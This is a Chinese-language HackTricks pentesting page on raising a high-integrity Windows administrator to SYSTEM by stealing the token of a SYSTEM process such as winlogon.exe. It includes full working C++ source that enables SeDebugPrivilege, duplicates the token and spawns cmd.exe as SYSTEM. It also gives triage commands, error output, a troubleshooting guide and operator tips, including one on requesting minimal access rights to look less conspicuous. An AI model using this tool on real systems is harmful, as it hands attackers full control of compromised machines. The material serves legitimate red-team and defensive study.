# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>从高完整性级别的 SeImpersonate 提升至 SYSTEM

{{#include ../../banners/hacktricks-training.md}}

本页介绍从**手动**将**高完整性级别的管理员进程**提升为 **`NT AUTHORITY\SYSTEM`** 的方法：**打开一个未受保护的 SYSTEM 进程，复制其令牌，并使用该令牌启动子进程**。

如果你只有 **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`**，但**无法打开合适的 SYSTEM 进程**，那么通常使用**Potato / 命名管道**路径更可靠：

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

如果你的目标不只是获取`SYSTEM`，还想获得**尽可能拥有更多权限的 SYSTEM 令牌**，也可以查看：

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>快速排查

尝试窃取令牌之前，先快速确认当前上下文：

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

实用说明：

- **高完整性级别**的管理员令牌通常足以**启用 `SeDebugPrivilege`**，并打开许多未受保护的 SYSTEM 进程。
- 调用方需要具有 **`CreateProcessWithTokenW` 所需的 `SeImpersonatePrivilege`**。如果该 API 返回错误 `1314`，请先复制 SYSTEM 主令牌，然后改用 `CreateProcessAsUserW`。
- 在现代 Windows 系统上，**`lsass.exe` 通常不是理想目标**，因为即使管理员拥有 `SeDebugPrivilege`，**LSA 保护 / PPL** 仍会阻止访问。优先选择 **`winlogon.exe`**、**`wininit.exe`**、**`services.exe`**，或较早启动且以 SYSTEM 身份运行的 **`svchost.exe`**。
- 并非所有 SYSTEM 进程的令牌都同样有用。如果你获得了 SYSTEM 权限，但发现缺少某些权限，请尝试换一个 SYSTEM 进程，而不要直接认定该技术失效。

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>谨慎选择 PID

要让此方法可靠地奏效，最简单的做法是**选择一个其 DACL 确实允许 Administrators 查询进程并复制其令牌的 SYSTEM 进程**。

建议先测试以下候选进程：

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- 一些较早启动、以 SYSTEM 身份运行的 `svchost.exe` 实例

默认情况下应避免：

- 已启用**RunAsPPL / LSA 保护**的主机上的 `lsass.exe`
- 即使启用 `SeDebugPrivilege` 后仍返回 `Access denied` 的受保护 / 安全敏感进程

你可以通过提升权限运行的 **Process Explorer** 或 **Process Hacker** 检查候选进程及其令牌 / ACL。

### <span class="translation-source-anchor" id="code"></span>代码

以下代码摘自[这篇访问令牌文章](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)。它接受**作为参数传入的进程 ID**，并以该进程的**用户身份**启动命令行 shell。<sup>[[3]](#references)</sup>\
在高完整性级别的进程中运行时，你可以**指定一个以 System 身份运行的进程的 PID**（例如 `winlogon`、`wininit`），然后以 SYSTEM 身份执行 `cmd.exe`。<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>实用的 API / 访问权限说明

示例使用了 `MAXIMUM_ALLOWED`，但在实际操作中，了解所需的最低权限很有帮助：

- `OpenProcessToken()` 只要求打开**进程句柄**时具有 **`PROCESS_QUERY_LIMITED_INFORMATION`** 权限。
- 要使用 `CreateProcessWithTokenW()`，**主令牌句柄**必须具有 **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`** 权限。<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` 必须创建一个**主令牌**（`TokenPrimary`），而不能只创建模拟令牌。
- 如果你已经模拟了 SYSTEM，但 `CreateProcessWithTokenW()` 仍因 `1314` 失败，可以改用 `CreateProcessAsUserW()`。

这意味着，**通常无需以 `PROCESS_ALL_ACCESS` 权限打开目标进程，这样做也比仅请求查询令牌所需的权限更惹眼**。

## <span class="translation-source-anchor" id="error"></span>错误

有时你可能会尝试模拟 System，但操作失败，并显示如下输出：

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

这意味着，即使你的运行完整性级别为 High，**你对目标进程/令牌也没有足够的权限**。\
我们来通过 **Process Explorer** 检查当前管理员对 `svchost.exe` 进程的权限（你也可以使用 **Process Hacker**）：

1. 选择一个 `svchost.exe` 进程
2. 右键单击 --> 属性
3. 在“安全”选项卡中，点击右下角的“权限”按钮
4. 点击“高级”
5. 选择“Administrators”，然后点击“编辑”
6. 点击“显示高级权限”

![代码 - 错误：6。点击“显示高级权限”](<../../images/image (437).png>)

上图列出了“Administrators”对所选进程拥有的全部权限（如你所见，对于 `svchost.exe`，他们只有“查询”权限）

查看“Administrators”对 `winlogon.exe` 拥有的权限：

![代码 - 错误：查看“Administrators”对 winlogon.exe 拥有的权限](<../../images/image (1102).png>)

在该进程中，“Administrators”可以“读取内存”和“读取权限”，这可能允许管理员模拟该进程使用的令牌。

### <span class="translation-source-anchor" id="common-failure-causes"></span>常见失败原因

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**：进程 DACL 阻止了你，或目标进程受**保护/PPL**。请换用另一个 SYSTEM 进程。
- **`DuplicateTokenEx()` -> `5 (Access denied)`**：打开令牌句柄时未授予足够的权限，或者目标令牌的 DACL 禁止复制。
- **`CreateProcessWithTokenW()` -> `1314`**：调用方当前未启用 **`SeImpersonatePrivilege`**。请先尝试启用该特权，或使用 `CreateProcessAsUserW()` 和复制的主令牌。
- 此前的步骤失败后出现 **`CreateProcessWithTokenW()` -> `1326`**：这通常只表示先前的令牌复制或模拟步骤失败，因此没有可用于启动子进程的主令牌。

## <span class="translation-source-anchor" id="operator-notes"></span>操作人员须知

- 如果你已经是**本地管理员且具有高完整性级别**，只是想快速手动提权至 SYSTEM，而不想启动服务或构造命名管道强制链，那么这种方法非常适合。
- 在经过强化的 Windows 11 / Server 环境中，**LSA 保护越来越常见**，因此假定 `lsass.exe` 始终可读的工作流程并不可靠。**`winlogon.exe` / `wininit.exe` / `services.exe` 通常是更好的首选**。<sup>[[2]](#references)</sup>
- 如果你进入的是**服务帐户**上下文，而不是提升权限的管理员桌面，那么**Potato 系列**通常比本页面介绍的方法更合适。



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Microsoft：CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost：滥用 Windows 令牌，在不接触 LSASS 的情况下攻陷 Active Directory](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [理解和滥用进程令牌 — 第二部分](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
